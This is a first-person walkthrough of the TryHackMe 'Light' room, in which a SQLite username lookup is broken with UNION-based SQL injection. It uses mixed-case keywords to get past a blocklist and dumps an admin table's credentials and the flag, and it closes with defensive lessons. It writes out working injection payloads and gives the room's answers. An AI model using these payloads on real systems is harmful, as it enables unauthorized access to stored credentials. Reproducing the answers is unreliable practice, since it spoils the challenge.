# TryHackMe: Light — Walkthrough

**Room:** Light
**Target:** `10.144.136.121`, port 1337 (the IP changes per deployment)
**Attack machine:** Kali Linux on WSL, over the TryHackMe VPN
**Tools:** `nc`
**Date solved:** 2026-12-31

## Summary

Light is a small database application that takes a username and returns that user's password. The username went straight into a SQLite query, so I used a UNION-based SQL injection to read the schema, found a hidden admin table, and dumped it. A keyword filter stood in the way, but it only took mixed-case keywords to get past it.

## Step 1: See how the app behaves

The room supplied the port and a starting username, `smokey`, so I skipped scanning and connected directly.

```bash
nc 10.144.136.121 1337
```

```
Welcome to the Light database!
Please enter your username: smokey
Password: vYQ5ngPpw8AdUmL
```

The app looked up my input and printed one value. That meant anything I could inject into the query had a place to be displayed.

## Step 2: Test for SQL injection

I entered a single quote to see whether my input was being handled safely.

```
Please enter your username: '
Error: unrecognized token: "''' LIMIT 30"
```

It wasn't. The error told me two things:

- **The database was probably SQLite.** `unrecognized token` is SQLite's error style.
- **My input sat inside single quotes, followed by `LIMIT 30`.**

From that, I guessed the query behind the prompt looked something like this:

```sql
SELECT password FROM <table> WHERE username = '<input>' LIMIT 30
```

## Step 3: Run into the filter

Since the app displayed one value, I planned a one-column UNION. My first attempt was blocked:

```
Please enter your username: ' UNION SELECT 1 '
Ahh there is a word in there I don't like :(
```

I had also pasted my guessed query into the prompt by mistake, and it got the same message. Pasting the app's own message back in was more interesting:

```
Error: near "t": syntax error
```

The apostrophe in `don't` had closed the string early, leaving the `t` to be read as SQL. That was a second confirmation of the injection. It also showed that quotes were allowed and that the filter was looking for particular words.

## Step 4: Bypass the filter with mixed case

SQL keywords aren't case-sensitive, but simple blocklists often are. I sent the same payload in mixed case:

```
Please enter your username: ' UnIoN SeLeCt 1 '
Password: 1
```

The `1` came back, so the filter was bypassed and the UNION worked with one column.

The trailing quote mattered. The app adds its own closing quote after the input, so ending my payload with `'` paired the two into an empty string, which SQLite accepted as an alias. The query stayed valid without needing a comment to cut off the rest.

## Step 5: Read the schema

I still didn't know any table names. SQLite stores its table definitions in `sqlite_master`, so I pulled them all, using `group_concat` to fit every row into the single value the app displays.

```
Please enter your username: ' UnIoN SeLeCt group_concat(sql) FrOm sqlite_master '
Password: CREATE TABLE usertable (
                   id INTEGER PRIMARY KEY,
                   username TEXT,
                   password INTEGER),CREATE TABLE admintable (
                   id INTEGER PRIMARY KEY,
                   username TEXT,
                   password INTEGER)
```

There were two tables. `usertable` looked like the one behind the normal lookup, which made `admintable` the obvious target.

## Step 6: Dump the admin table

I joined each username and password with a colon and concatenated the rows again:

```
Please enter your username: ' UnIoN SeLeCt group_concat(username || ':' || password) FrOm admintable '
Password: TryHackMeAdmin:mamZtAuMlrsEy5bp6q17,flag:THM{SQLit3_InJ3cTion_is_SimplE_nO?}
```

That one line held the admin username, the password and the flag.

## Answers

| Question | Answer |
|---|---|
| What is the admin username? | `TryHackMeAdmin` |
| What is the password to the username mentioned in question 1? | `mamZtAuMlrsEy5bp6q17` |
| What is the flag? | `THM{SQLit3_InJ3cTion_is_SimplE_nO?}` |

## Attack chain

1. A single quote produced a SQLite error, revealing the injection.
2. Uppercase `UNION SELECT` was blocked by a keyword filter.
3. Mixed case bypassed the filter.
4. `sqlite_master` revealed `admintable`.
5. A UNION with `group_concat` dumped the credentials and flag.

## Lessons learned

- **Use parameterized queries.** They would have stopped this attack at the first quote. Blocklisting words doesn't fix the injection.
- **Don't show raw database errors to users.** One error gave away the likely database engine and part of the query.
- **Hash stored passwords.** These were readable as soon as the table was dumped.
- **Keep admin data out of reach.** The public lookup had read access to a table it had no need for.
